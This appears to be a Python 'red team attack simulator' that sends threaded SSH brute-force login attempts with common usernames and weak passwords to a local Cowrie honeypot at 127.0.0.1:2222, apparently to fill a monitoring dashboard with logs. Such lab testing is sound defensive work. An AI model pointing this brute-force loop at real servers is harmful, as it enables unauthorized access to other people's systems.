import paramiko
import time
import random
import sys
import threading

# Target: The Local Docker Container
HOST = "127.0.0.1"
PORT = 2222

# Simulation Data
USERNAMES = ["root", "admin", "user", "support", "oracle", "test"]
PASSWORDS = ["123456", "password", "toor", "admin123", "qwerty", "master"]

def attack_attempt():
    """Performs a single real SSH connection attempt."""
    username = random.choice(USERNAMES)
    password = random.choice(PASSWORDS)
    
    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        
        # print(f" [*] Attacking {HOST}:{PORT} as {username}/{password}...", end="")
        
        # This will likely fail (Cowrie rejects or accepts fake), but it generates a log!
        client.connect(HOST, port=PORT, username=username, password=password, timeout=3, banner_timeout=3)
        
        client.close()
        # print(" Connected (Log Generated)")
        return True
        
    except paramiko.AuthenticationException:
        # print(" Auth Failed (Log Generated)")
        return True
    except Exception as e:
        # print(f" Connection Failed: {e}")
        return False

def start_red_team():
    print(f"💀 RED TEAM ATTACK SIMULATOR 💀")
    print(f"Targeting Real Sensor: {HOST}:{PORT}")
    print("------------------------------------------------")
    print("Generating REAL brute-force traffic...")
    
    count = 0
    try:
        while True:
            # Launch multiple threads to simulate botnet intensity
            threads = []
            for _ in range(random.randint(1, 4)):
                t = threading.Thread(target=attack_attempt)
                t.start()
                threads.append(t)
            
            for t in threads:
                t.join()
                count += 1
                
            print(f"\r[+] Attacks Launched: {count} | Logs should appear in Dashboard...", end="")
            time.sleep(random.uniform(0.5, 2.0))
            
    except KeyboardInterrupt:
        print("\n\n[!] Red Team operation stopped.")

if __name__ == "__main__":
    start_red_team()
